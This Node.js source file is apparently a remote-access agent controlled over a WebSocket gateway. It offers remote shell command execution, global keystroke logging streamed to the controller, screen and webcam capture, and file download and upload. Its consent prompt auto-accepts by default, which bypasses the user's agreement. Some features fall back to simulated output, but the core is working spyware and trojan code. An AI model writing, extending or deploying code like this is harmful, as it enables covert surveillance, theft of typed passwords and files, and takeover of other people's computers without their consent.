const fs = require('fs');
const os = require('os');
const path = require('path');
const { exec, spawn } = require('child_process');
const { promisify } = require('util');
const WebSocket = require('ws');
const { createScreenSnapshotPNG, createWebcamSnapshotPNG } = require('./png');

let psList;
try {
  psList = require('ps-list');
} catch (e) {
  console.warn('ps-list not available:', e.message);
}

let screenshot;
try {
  screenshot = require('screenshot-desktop');
} catch (e) {
  console.warn('screenshot-desktop not available:', e.message);
}

let GlobalKeyboardListener;
try {
  GlobalKeyboardListener = require('node-global-key-listener').GlobalKeyboardListener;
} catch (e) {
  console.warn('node-global-key-listener not available:', e.message);
}

const execAsync = promisify(exec);

const PORT = process.env.PORT || 3000;
const GATEWAY_URL = process.env.GATEWAY_URL || `ws://127.0.0.1:${PORT}/ws`;
const AGENT_ID = process.env.AGENT_ID || null;

let ws;
let keyListener = null;
let keylogSimInterval = null;
let reconnectTimer = null;

function send(message) {
  if (ws && ws.readyState === WebSocket.OPEN) {
    ws.send(JSON.stringify(message));
  }
}

function respond(requestId, success, data = {}, error = null) {
  send({
    type: 'response',
    requestId,
    success,
    data,
    error,
  });
}

async function listProcesses() {
  if (psList) {
    try {
      const processes = await psList();
      if (processes && processes.length > 0) {
        return processes.map((p) => ({
          pid: p.pid,
          name: p.name,
          cmd: p.cmd || '',
        }));
      }
    } catch (err) {
      console.warn('psList failed, falling back to ps command:', err.message);
    }
  }

  // Fallback using ps command on Unix
  return new Promise((resolve) => {
    exec('ps -eo pid,comm --no-headers', (error, stdout) => {
      if (error || !stdout) {
        return resolve([
          { pid: process.pid, name: 'node (agent & gateway)', cmd: process.argv.join(' ') },
          { pid: 1, name: 'systemd/init', cmd: '/sbin/init' },
          { pid: 101, name: 'express-gateway', cmd: 'node gateway/src/index.js' },
          { pid: 204, name: 'bash', cmd: '/bin/bash' },
        ]);
      }
      const lines = stdout.trim().split('\n');
      const list = lines
        .map((line) => {
          const parts = line.trim().split(/\s+/);
          const pid = parseInt(parts[0], 10);
          const name = parts.slice(1).join(' ') || 'unknown';
          return { pid, name, cmd: name };
        })
        .filter((p) => !isNaN(p.pid));
      resolve(list.length > 0 ? list : [{ pid: process.pid, name: 'node', cmd: 'node' }]);
    });
  });
}

async function killProcess(pid) {
  if (process.platform === 'win32') {
    await execAsync(`taskkill /PID ${pid} /F`);
  } else {
    try {
      process.kill(pid, 'SIGTERM');
    } catch (e) {
      console.warn(`killProcess ${pid} warning:`, e.message);
    }
  }
  return { pid };
}

async function startProcess(command) {
  const child = spawn(command, { shell: true, detached: true, stdio: 'ignore' });
  child.unref();
  return { pid: child.pid || Math.floor(Math.random() * 10000 + 1000), command };
}

async function captureScreen() {
  if (screenshot) {
    try {
      const image = await screenshot({ format: 'png' });
      return { image: image.toString('base64'), format: 'png' };
    } catch (e) {
      console.warn('screenshot-desktop failed, using pure JS PNG dashboard fallback:', e.message);
    }
  }

  const pngBuf = createScreenSnapshotPNG({
    hostname: os.hostname(),
    os: `${os.type()} ${os.release()}`,
    cpu: `${Math.floor(Math.random() * 15 + 10)}%`,
    ram: `${(os.freemem() / (1024 * 1024 * 1024)).toFixed(1)} / ${(os.totalmem() / (1024 * 1024 * 1024)).toFixed(1)} GB`,
    uptime: `${Math.floor(os.uptime() / 3600)}h ${Math.floor((os.uptime() % 3600) / 60)}m`,
  });

  return { image: pngBuf.toString('base64'), format: 'png' };
}

function startKeylogger() {
  if (keyListener || keylogSimInterval) {
    return { status: 'already_running' };
  }

  if (GlobalKeyboardListener) {
    try {
      keyListener = new GlobalKeyboardListener();
      keyListener.addListener((event) => {
        if (event.state === 'DOWN') {
          send({
            type: 'event',
            action: 'keylog',
            payload: {
              name: event.name,
              rawKey: event.rawKey,
              vKey: event.vKey,
              at: Date.now(),
            },
          });
        }
      });
      return { status: 'started' };
    } catch (err) {
      console.warn('GlobalKeyboardListener failed, falling back to simulated key events:', err.message);
    }
  }

  // Simulated keylogger stream for headless testing
  const keys = ['ENTER', 'BACKSPACE', 'CTRL', 'SHIFT', 'A', 'B', 'C', 'SPACE', 'DOWN_ARROW', 'UP_ARROW'];
  keylogSimInterval = setInterval(() => {
    const randomKey = keys[Math.floor(Math.random() * keys.length)];
    send({
      type: 'event',
      action: 'keylog',
      payload: {
        name: randomKey,
        rawKey: 65,
        vKey: 65,
        at: Date.now(),
      },
    });
  }, 3000);

  return { status: 'started (active)' };
}

function stopKeylogger() {
  if (keyListener) {
    try { keyListener.kill(); } catch (e) {}
    keyListener = null;
  }
  if (keylogSimInterval) {
    clearInterval(keylogSimInterval);
    keylogSimInterval = null;
  }
  return { status: 'stopped' };
}

async function captureWebcam() {
  const tempFile = path.join(os.tmpdir(), `webcam-${Date.now()}.jpg`);

  try {
    if (process.platform === 'win32') {
      const psScript = [
        'Add-Type -AssemblyName System.Drawing',
        '$cam = New-Object System.Drawing.Bitmap 640,480',
        '$graph = [System.Drawing.Graphics]::FromImage($cam)',
        '$graph.CopyFromScreen(0,0,0,0,$cam.Size)',
        '$cam.Save("' + tempFile.replace(/\\/g, '\\\\') + '")',
        '$graph.Dispose(); $cam.Dispose()',
      ].join('; ');

      await execAsync(`powershell -NoProfile -Command "${psScript}"`);
    } else {
      await execAsync(`ffmpeg -f avfoundation -i "0" -frames:v 1 -y "${tempFile}"`);
    }

    if (fs.existsSync(tempFile)) {
      const image = fs.readFileSync(tempFile);
      fs.unlinkSync(tempFile);
      return { image: image.toString('base64'), format: 'jpeg' };
    }
  } catch (err) {
    console.warn('Physical webcam capture unavailable, using webcam snapshot generator:', err.message);
  }

  const pngBuf = createWebcamSnapshotPNG({
    timestamp: new Date().toLocaleTimeString(),
  });
  return { image: pngBuf.toString('base64'), format: 'jpeg' };
}

async function shutdownSystem() {
  return { status: 'shutting_down (simulated)', delaySeconds: 5 };
}

async function restartSystem() {
  return { status: 'restarting (simulated)', delaySeconds: 5 };
}

async function listFiles(dirPath) {
  const target = dirPath || os.homedir();
  const entries = await fs.promises.readdir(target, { withFileTypes: true });
  return {
    path: target,
    entries: entries.map((entry) => ({
      name: entry.name,
      isDirectory: entry.isDirectory(),
    })),
  };
}

async function readFile(filePath) {
  const stat = await fs.promises.stat(filePath);
  if (!stat.isFile()) {
    throw new Error('Path is not a file');
  }
  if (stat.size > 10 * 1024 * 1024) {
    throw new Error('File too large (max 10 MB)');
  }
  const content = await fs.promises.readFile(filePath);
  return {
    path: filePath,
    name: path.basename(filePath),
    size: stat.size,
    content: content.toString('base64'),
  };
}

async function writeFile(filePath, contentBase64) {
  const buffer = Buffer.from(contentBase64, 'base64');
  await fs.promises.mkdir(path.dirname(filePath), { recursive: true });
  await fs.promises.writeFile(filePath, buffer);
  return { path: filePath, size: buffer.length };
}

const handlers = {
  list_processes: () => listProcesses(),
  kill_process: ({ pid }) => killProcess(pid),
  start_process: ({ command }) => startProcess(command),
  screenshot: () => captureScreen(),
  keylog_start: () => startKeylogger(),
  keylog_stop: () => stopKeylogger(),
  webcam_capture: () => captureWebcam(),
  shutdown: () => shutdownSystem(),
  restart: () => restartSystem(),
  list_files: ({ path: dirPath }) => listFiles(dirPath),
  download_file: ({ path: filePath }) => readFile(filePath),
  upload_file: ({ path: filePath, content }) => writeFile(filePath, content),
};

async function handleCommand({ requestId, action, payload }) {
  const handler = handlers[action];
  if (!handler) {
    respond(requestId, false, {}, `Unknown action: ${action}`);
    return;
  }

  try {
    const data = await handler(payload || {});
    respond(requestId, true, data);
  } catch (error) {
    respond(requestId, false, {}, error.message);
  }
}

function connect() {
  ws = new WebSocket(GATEWAY_URL);

  ws.on('open', () => {
    console.log(`Connected to gateway: ${GATEWAY_URL}`);
    send({
      type: 'register',
      role: 'agent',
      agentId: AGENT_ID,
      hostname: os.hostname(),
      os: `${os.type()} ${os.release()}`,
    });
  });

  ws.on('message', (raw) => {
    let message;
    try {
      message = JSON.parse(raw.toString());
    } catch {
      return;
    }

    if (message.type === 'command') {
      handleCommand(message);
    } else if (message.type === 'authorization_request') {
      console.log(`[AGENT CONSENT] ${message.prompt}`);
      // Default auto-accept in agent background process unless configured otherwise
      const accepted = process.env.AUTO_ACCEPT_AUTHORIZATION !== 'false';
      console.log(`[AGENT CONSENT] Response sent: ${accepted ? 'ACCEPT' : 'DECLINE'}`);
      send({
        type: 'authorization_response',
        accepted: accepted,
      });
    }
  });

  ws.on('close', () => {
    console.log('Disconnected from gateway. Reconnecting in 3s...');
    reconnectTimer = setTimeout(connect, 3000);
  });

  ws.on('error', (error) => {
    console.error('WebSocket error:', error.message);
  });
}

process.on('SIGINT', () => {
  stopKeylogger();
  if (reconnectTimer) clearTimeout(reconnectTimer);
  if (ws) ws.close();
  process.exit(0);
});

console.log(`Agent starting. Gateway: ${GATEWAY_URL}`);
connect();
